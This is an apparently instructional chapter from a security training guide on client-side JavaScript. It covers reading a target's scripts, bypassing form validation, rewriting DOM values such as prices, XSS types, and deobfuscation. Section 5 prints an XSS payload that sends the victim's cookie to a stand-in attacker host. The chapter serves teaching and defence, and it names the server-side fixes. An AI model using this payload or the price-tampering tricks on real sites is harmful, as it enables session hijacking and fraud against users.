---
title: "Web — Client-Side JavaScript"
theme: "Web & Offensive"
level: "Intermediate"
language: en
related_rooms:
  - "JavaScript Essentials"
tags: [web, javascript, dom, xss, client-validation, obfuscation, injection]
updated: 2026-09-20
---

# Web — Client-Side JavaScript

> **In one sentence.** JavaScript runs **in the victim's browser** — so under your total control
> when you are that "victim", and under the attacker's control when they manage to inject it into
> others. That is the chapter's double lesson: what the developer puts client-side, you read and
> modify; and if you can run your JS in another user's browser, you act **on their behalf** (XSS).

**Guiding analogy.** Client-side JavaScript is the **locksmith who hands you their tools at the
door**. The developer sends you all their validation code, their checks, sometimes their secrets
— straight into your browser. Believing you will not examine them and turn them against the lock
is chapter 16's lost bet: **client-side security does not exist**.

---

## 1. What JavaScript does, and where

JavaScript is the language that makes a page **interactive**: reacting to clicks, validating
forms, loading data without reloading the page, animating. It runs **in the browser** (client
side), not on the server.

It integrates three ways:

```html
<!-- 1. Internal: in the page -->
<script> alert("Hello"); </script>

<!-- 2. External: separate file (the most common) -->
<script src="/js/app.js"></script>

<!-- 3. Inline: in an attribute (an XSS vector!) -->
<button onclick="deleteItem()">Delete</button>
```

> **Think like an operator — read the target's JS.** The first reflex on a web app: **open the
> `.js` files** (the browser's Sources tab, or download `/js/app.js`). You regularly find:
> **hidden API endpoints** (`/api/admin/...`), **keys** left hardcoded, the **validation logic**
> (to understand how to bypass it), telling **comments**. Client-side code is a map of the back
> end offered to whoever reads it.

---

## 2. The language building blocks (to read and exploit)

You need not be a developer, but knowing how to **read** JS is essential:

```javascript
let x = 5;              // mutable variable
const API = "/api";    // constant
// Types: numbers, "text" strings, booleans true/false, arrays [1,2], objects {key:val}

function check(pwd) {              // a function
  if (pwd === "admin123") {        // condition (=== compares)
    return true;
  }
  return false;
}

for (let i = 0; i < 10; i++) { }   // loop
```

> **Think like an operator — the logic reveals the flaw.** Reading a validation function is
> reading **how to fool it**. If the code contains `if (pwd === "admin123")`, the password is **in
> cleartext in your browser**. If a form's validation is a JS function, you can call it yourself
> with the right parameters, or simply delete it.

---

## 3. The DOM and page manipulation

The **DOM** (*Document Object Model*) is the representation of the page that JavaScript can read
and **modify live**. It is what lets you change what the browser displays.

```javascript
document.getElementById("price").innerText = "0";     // change a displayed price
document.querySelector("#button").disabled = false;   // re-enable a greyed-out button
document.cookie;                                       // read the cookies (except HttpOnly)
```

> **Disobey — the greyed-out button and the hidden field.** A `disabled` button, a `hidden`
> field, a "hardcoded" price: all of it lives in the DOM, **which you control**. The browser
> console lets you re-enable the button, reveal the field, change the value — before even sending
> anything. It is the direct demonstration of "disobey": the displayed constraint is just a
> property you rewrite.

---

## 4. Client-side validation — the illusion of security

Many sites validate forms in JavaScript: "the password must be 8 characters", "this field only
accepts digits". **This is not security.**

> **The principle, hammered home.** Client-side validation exists for **comfort** (avoiding a
> server round-trip for an obvious mistake), **never** for security. It runs on your machine, so
> you disable it, bypass it, or send the request **without going through the form** (Burp, chapter
> 19). If the server does not re-validate, the flaw is gaping. The developer's golden rule — hence
> the operator's angle of attack: **never trust client input**.

Three ways to bypass a JS validation:

1. Disable JavaScript, or modify the DOM (console).
2. Intercept the request and modify it after validation (Burp).
3. Call the API directly, without the interface (`curl`, Postman).

---

## 5. XSS — injecting your JavaScript into others

The chapter's other face: if the JS **you write** runs in **another user's** browser, you act on
their behalf. This is **XSS** (*Cross-Site Scripting*), one of the most widespread web flaws.

**The mechanism.** A site displays a user input **without sanitising it**. You inject code instead
of text; the victim's browser executes it:

```html
<!-- Input injected into a field (comment, username, search…) -->
<script>document.location='http://attacker/steal?c='+document.cookie</script>
```

Three types:

| Type | Where the payload lives | Reach |
|---|---|---|
| **Reflected** | In the URL, echoed into the page | The victim must click a booby-trapped link |
| **Stored** | Saved in the database (comment, profile) | Hits **every** visitor of the page — the worst |
| **DOM-based** | DOM manipulation client-side | Without going through the server |

> **Think like an operator — what XSS enables.** Running JS in the victim's browser means:
> **stealing their session cookie** (chapter 16 → impersonation), **acting on their behalf**
> (changing their password, posting as them), **capturing their keystrokes**, **redirecting** to a
> phishing site. A stored XSS on a page viewed by an admin = compromise of the admin account. The
> fix is **escaping/sanitising** any displayed input, and the **CSP** (chapter 16).

---

## 6. Obfuscation and deobfuscation

Malicious (or proprietary) JavaScript is often **obfuscated**: made unreadable to hide its intent
(`var _0x3a=['\x68\x74\x74\x70'...]`). This is **not** encryption (chapter 12) — just reversible
scrambling.

> **Think like an operator — deobfuscate.** Obfuscated JS is **deobfuscated**: online tools
> (de-obfuscator), the browser DevTools ("Pretty print" `{}`), or CyberChef (chapter 29).
> Obfuscation slows analysis, it does not prevent it — because the code must **eventually run in
> cleartext** in the browser to work. You catch it at execution time. It is the web counterpart of
> malware *stack strings* (chapter 28).

---

## 7. Disobey

- **You are told "this field only accepts digits" (JS validation).** It runs on your machine:
  disable it, or send the request without the form. The server receives your letters.
- **You are told "this button is disabled".** `document.querySelector('#b').disabled=false` in the
  console. `disabled` is a DOM property, not a lock.
- **You are told "the price is fixed at £50".** If it is computed or checked client-side, you set
  it to 0 in the DOM or in the request. Only the server should set the price — often it trusts the
  client.
- **You are told "this JavaScript is protected/obfuscated".** It must run in cleartext to work:
  DevTools and a deobfuscator reveal it. "Protected" meant "slowed down".

> **Principle.** JavaScript embodies the web's founding error: the developer sends their logic **to
> the adversary** and hopes they will not touch it. Everything that reaches the browser —
> validation, secrets, buttons, prices — now belongs to the user. And when the operator manages to
> run **their** JavaScript in someone else's browser (XSS), the relationship reverses: they now
> control the victim's browser. On the client side, trust always flows the wrong way.

---

## Key takeaways

1. **JavaScript runs on the client**: you read it, modify it, ignore it.
2. **Read the target's `.js`**: hidden endpoints, hardcoded keys, validation logic.
3. **Client-side validation is not security**: bypassable three ways.
4. **The DOM is yours**: greyed button, hidden field, displayed price — all rewritable.
5. **XSS**: run your JS in another's browser → steal the session, act as them (stored = worst).
6. **Obfuscate ≠ encrypt**: JS is deobfuscated, it must run in cleartext.
7. The server fix: **never trust client input**, escape all output.

---

## See also

- [[16-web-fundamentals]] — front/back end, session cookies (stolen by XSS)
- [[18-web-sql-injection]] — the other great injection (server-side this time)
- [[19-web-burp-suite]] — sending requests without the form
- [[21-owasp-top-10]] — XSS and injection in the flaw ranking
- [[29-malware-cyberchef]] — deobfuscating code
- Room note: [[../rooms/javascript-essentials]]
